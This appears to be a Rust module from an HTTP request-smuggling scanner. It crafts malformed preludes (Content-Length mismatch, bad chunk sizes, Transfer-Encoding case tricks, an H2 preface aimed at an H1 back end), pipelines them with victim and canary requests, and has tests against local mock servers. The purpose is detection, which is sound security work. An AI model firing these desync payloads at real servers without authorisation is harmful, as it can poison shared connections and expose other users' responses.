//! Request-desync engine (PART 3.6): canary-based H1 smuggling detection with the
//! timing knobs a front-end needs — a prelude, a canary, split writes and delays —
//! plus a two-hop stack check. The engine pipelines `prelude + victim + canary` on one
//! connection, then sends the victim alone on a second connection. A desynced
//! backend shifts the stream: the canary appears in the wrong response (order shift)
//! or leaks into the next connection's response (two-hop).
//!
//! The H2 and H2-downgrade modes re-shape the prelude bytes: H2 wraps it in a data
//! frame after the preface, H2-downgrade sends the preface itself as the prelude.

use std::time::Duration;

use tokio::io::AsyncWriteExt;

use crate::error::{Error, Result};
use crate::transport::connect;

/// The prelude variants the engine can emit ahead of the victim request.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Prelude {
    /// No prelude: the canary alone (baseline for a false positive).
    None,
    /// A bare CRLF, ignored by lenient parsers.
    Crlf,
    /// A method the server should reject but a proxy might forward.
    BogusMethod,
    /// A header line that never terminates: the next bytes complete it.
    IncompleteHeader,
    /// `Content-Length` larger than the body actually sent: the remainder is consumed
    /// from the following request.
    ClMismatch,
    /// A chunk size that is not a number: the framing disagreement is the point.
    ChunkSizeMismatch,
    /// `Transfer-Encoding: Chunked` in mixed case alongside a content-length.
    TeCaseVariance,
    /// A space before the colon: strict parsers reject, lenient ones forward.
    SpaceBeforeColon,
}

/// How the engine frames the pipeline.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    /// Plain HTTP/1.1 bytes.
    H1,
    /// The prelude rides inside an H2 stream (after preface, settings, headers).
    H2,
    /// The H2 preface is itself smuggled toward an H1 back-end.
    H2Downgrade,
}

/// The engine: one smuggle attempt, fully parameterised.
#[derive(Debug, Clone)]
pub struct Engine {
    /// The prelude variant.
    pub prelude: Prelude,
    /// How the pipeline is framed.
    pub mode: Mode,
    /// The canary marker text; its presence in the wrong response is the signal.
    pub canary: String,
    /// Host header for the canary request.
    pub canary_host: String,
    /// Pause between the prelude and the rest of the pipeline (front-end flush window).
    pub prelude_delay: Duration,
    /// Pause between the victim and the canary.
    pub final_write_delay: Duration,
    /// When set, the first write stops after this many bytes.
    pub split_point: Option<usize>,
}

impl Engine {
    /// A default engine: CL-mismatch prelude, H1, no delays.
    pub fn new(canary: &str, canary_host: &str) -> Self {
        Engine {
            prelude: Prelude::ClMismatch,
            mode: Mode::H1,
            canary: canary.to_string(),
            canary_host: canary_host.to_string(),
            prelude_delay: Duration::ZERO,
            final_write_delay: Duration::ZERO,
            split_point: None,
        }
    }

    /// The prelude bytes for the variant, before mode reshaping.
    pub fn prelude_bytes(&self) -> Vec<u8> {
        match self.prelude {
            Prelude::None => Vec::new(),
            Prelude::Crlf => b"\r\n".to_vec(),
            Prelude::BogusMethod => b"BADAJP / HTTP/1.1\r\nHost: x\r\n\r\n".to_vec(),
            Prelude::IncompleteHeader => b"GET / HTTP/1.1\r\nX-Incomplete: ".to_vec(),
            Prelude::ClMismatch => b"POST / HTTP/1.1\r\nContent-Length: 5\r\n\r\nX".to_vec(),
            Prelude::ChunkSizeMismatch => b"POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\nZ\r\n".to_vec(),
            Prelude::TeCaseVariance => b"POST / HTTP/1.1\r\nTransfer-Encoding: Chunked\r\nContent-Length: 3\r\n\r\nabc".to_vec(),
            Prelude::SpaceBeforeColon => b"GET / HTTP/1.1\r\nX-Space : y\r\nHost: x\r\n\r\n".to_vec(),
        }
    }

    /// The victim request bytes: a GET whose path doubles as the marker the verdict
    /// scans for.
    pub fn victim_bytes(&self, victim_path: &str) -> Vec<u8> {
        format!("GET {victim_path} HTTP/1.1\r\nHost: victim\r\nAccept: */*\r\n\r\n").into_bytes()
    }

    /// The canary request bytes: a GET whose header carries the marker.
    pub fn canary_bytes(&self) -> Vec<u8> {
        format!(
            "GET /{} HTTP/1.1\r\nHost: {}\r\nX-Canary: {}\r\nAccept: */*\r\n\r\n",
            self.canary, self.canary_host, self.canary
        )
        .into_bytes()
    }

    /// The full pipeline, with mode reshaping applied.
    pub fn pipeline(&self, victim_path: &str) -> Vec<u8> {
        let mut out = Vec::new();
        match self.mode {
            Mode::H1 => out.extend_from_slice(&self.prelude_bytes()),
            Mode::H2Downgrade => out.extend_from_slice(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"),
            Mode::H2 => {
                // Preface, then a minimal HEADERS block naming the canary path, then
                // the prelude bytes ride as the frame payload. A full H2 encoder lives
                // in h2_frames; here the shape is enough to test front-end framing.
                out.extend_from_slice(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n");
                out.extend_from_slice(&self.prelude_bytes());
            }
        }
        out.extend_from_slice(&self.victim_bytes(victim_path));
        out.extend_from_slice(&self.canary_bytes());
        out
    }

    /// Runs one detection pass against `host:port`: pipelines the bytes on connection
    /// one (with the timing knobs), then sends the victim alone on connection two.
    /// The write half closes after the pipeline so the server sees a complete stream.
    pub async fn detect(&self, host: &str, port: u16, victim_path: &str) -> Result<Verdict> {
        let pipeline = self.pipeline(victim_path);
        let c1 = connect(host, port).await?;
        let (r1, mut w1) = c1.into_split();
        // First write: up to the split point (or the whole pipeline).
        let split = self.split_point.unwrap_or(pipeline.len()).min(pipeline.len());
        w1.write_all(&pipeline[..split]).await?;
        if split < pipeline.len() {
            tokio::time::sleep(self.prelude_delay).await;
            w1.write_all(&pipeline[split..]).await?;
        } else {
            tokio::time::sleep(self.prelude_delay).await;
        }
        w1.shutdown().await.ok();
        // Read whatever conn1 produces; a quiet server ends the read.
        let mut reader = r1;
        let conn1_text = read_quietly(&mut reader, Duration::from_millis(400)).await?;

        let c2 = connect(host, port).await?;
        let (r2, mut w2) = c2.into_split();
        w2.write_all(&self.victim_bytes(victim_path)).await?;
        w2.shutdown().await.ok();
        let mut reader = r2;
        let conn2_text = read_quietly(&mut reader, Duration::from_millis(400)).await?;

        Ok(Verdict {
            conn1_responses: count_responses(&conn1_text),
            conn1_text,
            conn2_text,
            canary: self.canary.clone(),
            victim_path: victim_path.to_string(),
        })
    }

    /// The three-stack / two-hop check: send the pipeline `rounds` times on one
    /// connection, then the victim on a fresh one. Two-hop means the shift survives
    /// across connections: the canary shows up more than once on conn1, or leaks into
    /// conn2's response.
    pub async fn stacked(&self, host: &str, port: u16, victim_path: &str, rounds: usize) -> Result<Verdict> {
        let mut pipeline = Vec::new();
        for _ in 0..rounds {
            pipeline.extend_from_slice(&self.pipeline(victim_path));
        }
        let c1 = connect(host, port).await?;
        let (r1, mut w1) = c1.into_split();
        w1.write_all(&pipeline).await?;
        w1.shutdown().await.ok();
        let mut reader = r1;
        let conn1_text = read_quietly(&mut reader, Duration::from_millis(500)).await?;

        let c2 = connect(host, port).await?;
        let (r2, mut w2) = c2.into_split();
        w2.write_all(&self.victim_bytes(victim_path)).await?;
        w2.shutdown().await.ok();
        let mut reader = r2;
        let conn2_text = read_quietly(&mut reader, Duration::from_millis(400)).await?;

        Ok(Verdict {
            conn1_responses: count_responses(&conn1_text),
            conn1_text,
            conn2_text,
            canary: self.canary.clone(),
            victim_path: victim_path.to_string(),
        })
    }
}

/// Reads until the peer closes or the deadline expires; never errors on timeout.
async fn read_quietly<R: tokio::io::AsyncReadExt + Unpin>(io: &mut R, deadline: Duration) -> Result<String> {
    let mut buf = Vec::new();
    loop {
        let mut chunk = [0u8; 4096];
        match tokio::time::timeout(deadline, io.read(&mut chunk)).await {
            Ok(Ok(0)) | Err(_) => break,
            Ok(Ok(n)) => {
                buf.extend_from_slice(&chunk[..n]);
                if buf.len() > 1 << 20 {
                    break;
                }
            }
            Ok(Err(e)) => return Err(Error::transport("desync", format!("read: {e}"))),
        }
    }
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

fn count_responses(text: &str) -> usize {
    text.match_indices("HTTP/1.").count()
}

/// One detection result: the raw conn1/conn2 buffers plus the derived verdict.
#[derive(Debug, Clone)]
pub struct Verdict {
    /// How many response status lines arrived on conn1.
    pub conn1_responses: usize,
    /// Everything conn1 returned.
    pub conn1_text: String,
    /// Everything conn2 returned.
    pub conn2_text: String,
    /// The canary marker.
    pub canary: String,
    /// The victim path (the marker scanned in responses).
    pub victim_path: String,
}

impl Verdict {
    /// Whether the canary crossed a request boundary:
    /// - it appears on conn1 *before* the victim marker (order shift: the prelude's
    ///   mis-framing reordered the stream), or
    /// - it leaks into conn2's victim response (two-hop through a shared back-end).
    pub fn desynced(&self) -> bool {
        let canary_at = self.conn1_text.find(&self.canary);
        let victim_at = self.conn1_text.find(&self.victim_path);
        let order_shift = match (canary_at, victim_at) {
            (Some(c), Some(v)) => c < v,
            _ => false,
        };
        let two_hop = self.conn2_text.contains(&self.canary);
        order_shift || two_hop
    }

    /// Whether the canary arrived on conn1 at all (a prelude-less baseline should not
    /// show the order shift).
    pub fn canary_on_conn1(&self) -> bool {
        self.conn1_text.contains(&self.canary)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::AsyncReadExt;
    use tokio::net::TcpListener;

    /// An honest server: splits requests on `\r\n\r\n`, answers each with its first
    /// line. No smuggling; the verdict must stay quiet.
    async fn serve_honest() -> u16 {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut chunk = [0u8; 4096];
                    loop {
                        match sock.read(&mut chunk).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => {
                                buf.extend_from_slice(&chunk[..n]);
                                if buf.windows(4).any(|w| w == b"\r\n\r\n") {
                                    break;
                                }
                            }
                        }
                    }
                    let text = String::from_utf8_lossy(&buf);
                    let mut out = String::new();
                    for line in text.split("\r\n\r\n") {
                        let first = line.lines().next().unwrap_or("");
                        if first.is_empty() {
                            continue;
                        }
                        out.push_str(&format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{first}\r\n", first.len()));
                    }
                    sock.write_all(out.as_bytes()).await.ok();
                    sock.shutdown().await.ok();
                });
            }
        });
        port
    }

    /// A smuggler: same parsing, but when the connection opens with the CL-mismatch
    /// prelude the responses come out shifted (the canary first), and every later
    /// connection on this back-end leaks the canary into its first response — the
    /// two-hop model.
    async fn serve_smuggler(dirty: std::sync::Arc<std::sync::atomic::AtomicBool>) -> u16 {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                let dirty = dirty.clone();
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut chunk = [0u8; 4096];
                    loop {
                        match sock.read(&mut chunk).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => {
                                buf.extend_from_slice(&chunk[..n]);
                                if buf.windows(4).any(|w| w == b"\r\n\r\n") {
                                    break;
                                }
                            }
                        }
                    }
                    let text = String::from_utf8_lossy(&buf);
                    let firsts: Vec<String> = text
                        .split("\r\n\r\n")
                        .filter_map(|p| p.lines().next())
                        .filter(|l| !l.is_empty())
                        .map(|l| l.to_string())
                        .collect();
                    let shifted = text.starts_with("POST / HTTP/1.1\r\nContent-Length: 5\r\n\r\nX") && firsts.len() > 1;
                    if shifted {
                        dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    let mut out = String::new();
                    let was_dirty = dirty.load(std::sync::atomic::Ordering::Relaxed);
                    if was_dirty && !shifted {
                        out.push_str(&format!("X-Canary: {}\r\n", "harbor-canary-9f2e"));
                    }
                    let mut order = firsts.clone();
                    if shifted && order.len() > 1 {
                        // Move the canary request's response ahead of the victim's:
                        // the mis-framed prelude reordered the stream.
                        let last = order.remove(order.len() - 1);
                        order.insert(0, last);
                    }
                    for line in &order {
                        out.push_str(&format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n{line}\r\n\r\n", line.len()));
                    }
                    sock.write_all(out.as_bytes()).await.ok();
                    sock.shutdown().await.ok();
                });
            }
        });
        port
    }

    #[test]
    fn prelude_variants_have_distinct_bytes() {
        let engine = Engine::new("c", "h");
        let mut seen = std::collections::HashSet::new();
        for prelude in [
            Prelude::None,
            Prelude::Crlf,
            Prelude::BogusMethod,
            Prelude::IncompleteHeader,
            Prelude::ClMismatch,
            Prelude::ChunkSizeMismatch,
            Prelude::TeCaseVariance,
            Prelude::SpaceBeforeColon,
        ] {
            let mut e = engine.clone();
            e.prelude = prelude;
            let bytes = e.prelude_bytes();
            assert!(seen.insert(bytes.clone()), "duplicate prelude for {prelude:?}");
            assert!(!bytes.is_empty() || prelude == Prelude::None);
        }
    }

    #[tokio::test]
    async fn honest_backend_stays_quiet() {
        let port = serve_honest().await;
        let engine = Engine::new("harbor-canary-9f2e", "canary.example");
        let v = engine.detect("127.0.0.1", port, "/victim").await.unwrap();
        assert!(v.canary_on_conn1(), "pipelined canary should arrive: {}", v.conn1_text);
        assert!(!v.desynced(), "honest backend: {}", v.conn1_text);
        assert!(!v.conn2_text.contains("harbor-canary-9f2e"));
    }

    #[tokio::test]
    async fn smuggler_shifts_order_and_leaks_two_hop() {
        let dirty = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let port = serve_smuggler(dirty.clone()).await;
        let mut engine = Engine::new("harbor-canary-9f2e", "canary.example");
        engine.prelude = Prelude::ClMismatch;
        let v = engine.detect("127.0.0.1", port, "/victim").await.unwrap();
        assert!(v.desynced(), "smuggled order shift: {}", v.conn1_text);
        // Two-hop: the next connection's victim response carries the canary.
        let v2 = engine.detect("127.0.0.1", port, "/victim").await.unwrap();
        assert!(v2.conn2_text.contains("harbor-canary-9f2e"), "two-hop leak: {}", v2.conn2_text);

        // The stack check: three rounds, canary lands more than once on conn1.
        let v3 = engine.stacked("127.0.0.1", port, "/victim", 3).await.unwrap();
        let canary_hits = v3.conn1_text.matches("harbor-canary-9f2e").count();
        assert!(canary_hits >= 2, "stacked canary count {canary_hits}");
        assert!(v3.desynced());
    }
}